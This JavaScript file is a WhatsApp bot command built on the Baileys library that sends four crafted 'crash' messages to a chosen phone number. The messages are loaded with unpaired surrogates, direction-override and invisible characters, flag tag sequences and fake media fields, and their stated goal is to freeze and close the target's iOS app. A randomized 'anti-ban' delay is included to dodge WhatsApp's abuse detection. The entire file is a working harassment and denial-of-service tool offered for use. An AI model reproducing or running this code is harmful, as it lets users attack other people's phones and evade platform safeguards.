// IOS BUG - REAL CRASH PAYLOAD
// Anti-ban delay built in - 3-8s random between payloads

const { generateWAMessageFromContent } = require("@whiskeysockets/baileys");

const delay = (ms) => new Promise((res) => setTimeout(res, ms));
const antiBanDelay = () => delay(Math.floor(Math.random() * 5000) + 3000);

function digits(value) {
  return String(value || "").split(":")[0].replace(/\D/g, "");
}

function normalizeTarget(value) {
  if (!value) return null;
  const target = String(value).trim();
  if (target.endsWith("@s.whatsapp.net") || target.endsWith("@lid")) return target;
  const number = digits(target);
  if (number.length < 7 || number.length > 18) return null;
  return `${number}@s.whatsapp.net`;
}

// PAYLOAD 1 - orderMessage with unpaired surrogates + RTL overrides
function buildPayload1(target) {
  const heavy =
    "\uD800".repeat(15000) +
    "\uDBFF\uDFFE\uDBFF\uDFFF".repeat(10000) +
    "\u200E\u200F\u202A\u202B\u202C\u202D\u202E\u2066\u2067\u2068\u2069".repeat(20000);

  return generateWAMessageFromContent(
    target,
    {
      orderMessage: {
        itemCount: 999999999,
        status: 1,
        surface: 1,
        message: heavy,
        orderTitle: "🍎💀 IOS BUG",
        sellerJid: target
      }
    },
    { userJid: target }
  );
}

// PAYLOAD 2 - interactiveResponseMessage with flag tag sequences
function buildPayload2(target) {
  const flagCrash =
    String.fromCodePoint(0x1F3F4, 0xE0067, 0xE0062, 0xE0073, 0xE0063, 0xE0074, 0xE007F).repeat(8000) +
    "\u200E\u200F\u202A\u202B\u202C\u202D\u202E".repeat(25000) +
    "𑜰𑜱𑜲𑜳𑜴𑜵𑜶𑜷𑜸𑜹𑜺𑜻𑜼𑜽𑜾𑜿".repeat(12000);

  return generateWAMessageFromContent(
    target,
    {
      viewOnceMessage: {
        message: {
          messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2
          },
          interactiveResponseMessage: {
            body: {
              text: "🍎💀 IOS BUG",
              formatType: "DEFAULT"
            },
            nativeFlowResponseMessage: {
              name: "galaxy_message",
              paramsJson: JSON.stringify({
                screen_0_TextInput_0: flagCrash,
                screen_0_TextInput_1: flagCrash,
                screen_1_TextInput_0: flagCrash,
                screen_1_TextInput_1: flagCrash,
                screen_2_Dropdown_0: flagCrash,
                screen_2_Dropdown_1: flagCrash,
                flow_token: flagCrash
              }),
              version: 3
            }
          }
        }
      }
    },
    { userJid: target }
  );
}

// PAYLOAD 3 - albumMessage with 50 heavy image cards
function buildPayload3(target) {
  const heavyImg = Buffer.from(
    "\u200E\u200F\u202A\u202B\u202C\u202D\u202E\u2066\u2067\u2068\u2069".repeat(5000) +
    "\uD800\uDC00".repeat(3000)
  );

  const album = Array.from({ length: 50 }, () => ({
    imageMessage: {
      url: "https://mmg.whatsapp.net" + heavyImg.toString("latin1").substring(0, 2000),
      mimetype: "image/jpeg",
      caption: "🍎💀 IOS BUG",
      fileSha256: heavyImg.toString("base64").substring(0, 44),
      fileLength: "99999999999",
      height: 999999,
      width: 999999,
      mediaKey: heavyImg.toString("base64").substring(0, 32),
      fileEncSha256: heavyImg.toString("base64").substring(0, 44),
      directPath: heavyImg.toString("latin1").substring(0, 2000),
      mediaKeyTimestamp: "9999999999",
      jpegThumbnail: heavyImg
    }
  ));

  return generateWAMessageFromContent(
    target,
    {
      albumMessage: {
        album: album,
        messageContextInfo: {
          deviceListMetadata: {},
          deviceListMetadataVersion: 2
        }
      }
    },
    { userJid: target }
  );
}

// PAYLOAD 4 - liveLocation viewOnce heavy invisible chars
function buildPayload4(target) {
  const heavy =
    "\u200B\u200C\u200D\u2060\uFEFF".repeat(30000) +
    "\u0000\u0001\u0002\u0003\u0004\u0005\u0006\u0007\u0008\u000E".repeat(10000) +
    "𑜰𑜱𑜲𑜳𑜴𑜵𑜶𑜷𑜸𑜹𑜺𑜻𑜼𑜽𑜾𑜿".repeat(15000);

  return generateWAMessageFromContent(
    target,
    {
      viewOnceMessage: {
        message: {
          messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2
          },
          liveLocationMessage: {
            message: heavy,
            contextInfo: {
              mentionedJid: [target]
            }
          }
        }
      }
    },
    { userJid: target }
  );
}

module.exports = {
  name: "iosbug",
  aliases: ["ibug", "ios"],
  desc: "IOS-specific crash bug - freezes and closes target app",
  category: "Owner",
  ownerOnly: true,

  execute: async ({ from, reply, sock, isOwner, m, args }) => {
    if (!isOwner)
      return reply("⛔ *Owners only!*");

    const contextInfo =
      m?.message?.extendedTextMessage?.contextInfo ||
      m?.message?.imageMessage?.contextInfo ||
      m?.message?.videoMessage?.contextInfo ||
      {};

    let target = normalizeTarget(
      contextInfo.participant ||
      contextInfo.participantAlt ||
      contextInfo.mentionedJid?.[0]
    );

    if (!target && args[0]) target = normalizeTarget(args[0]);

    if (!target) {
      return reply(
        "🍎💀 *IOS BUG*\n\n" +
        "Usage:\n" +
        ".iosbug @user\n" +
        ".iosbug 2348012345678\n" +
        "Reply to a message with .iosbug\n\n" +
        "⏳ Anti-ban delay: ON (3-8s between payloads)"
      );
    }

    const targetNumber = digits(target);
    const botNumber = digits(sock.user?.id);

    if (targetNumber === botNumber) {
      return reply("❌ Cannot bug the bot itself.");
    }

    await reply(
      `🍎💀 *IOS BUG STARTED*\n\n` +
      `🎯 Target: @${targetNumber}\n` +
      `📦 Payloads: 4 (order + interactive + album + liveLocation)\n` +
      `⏳ Anti-ban delay: 3-8s random\n\n` +
      `⚠️ *Sending now...*`,
      { mentions: [target] }
    );

    let sentCount = 0;
    let failedCount = 0;

    const payloads = [
      buildPayload1(target),
      buildPayload2(target),
      buildPayload3(target),
      buildPayload4(target)
    ];

    try {
      for (const payload of payloads) {
        try {
          await sock.relayMessage(
            target,
            payload.message,
            { messageId: payload.key.id }
          );
          sentCount++;
        } catch (e) {
          failedCount++;
          console.log("[IOS BUG] Payload failed:", e?.message);
        }

        if (payloads.indexOf(payload) < payloads.length - 1) {
          await antiBanDelay();
        }
      }

      let report =
        `┏━━━━━━━━━━━━━━━━━❍\n` +
        `┃ 🍎💀 *IOS BUG COMPLETE*\n` +
        `┗━━━━━━━━━━━━━━━━━❍\n` +
        `┃ 🎯 Target: @${targetNumber}\n` +
        `┃ 📦 Payloads sent: ${sentCount}/4}\n` +
        `┃ ❌ Failed: ${failedCount}\n` +
        `┗━━━━━━━━━━━━━━━━━❍`;

      if (sentCount === 0) {
        report += `\n┃ ❌ All payloads failed. Try again.`;
      } else if (sentCount < 4) {
        report += `\n┃ ⚠️ Partial success. Target partially bugged.`;
      } else {
        report += `\n┃ ✅ Full destroy. All 4 payloads landed.`;
      }

      report += `\n┗━━━━━━━━━━━━━━━━━❍`;

      await sock.sendMessage(from, {
        text: report,
        mentions: [target]
      });

    } catch (error) {
      console.log("[IOS BUG ERROR]", error);
      await reply(
        "⚠️ Bug failed midway.\n" +
        `📦 Sent: ${sentCount}/4}\n` +
        "❌ Error: " + (error?.message || "Unknown")
      );
    }
  }
};
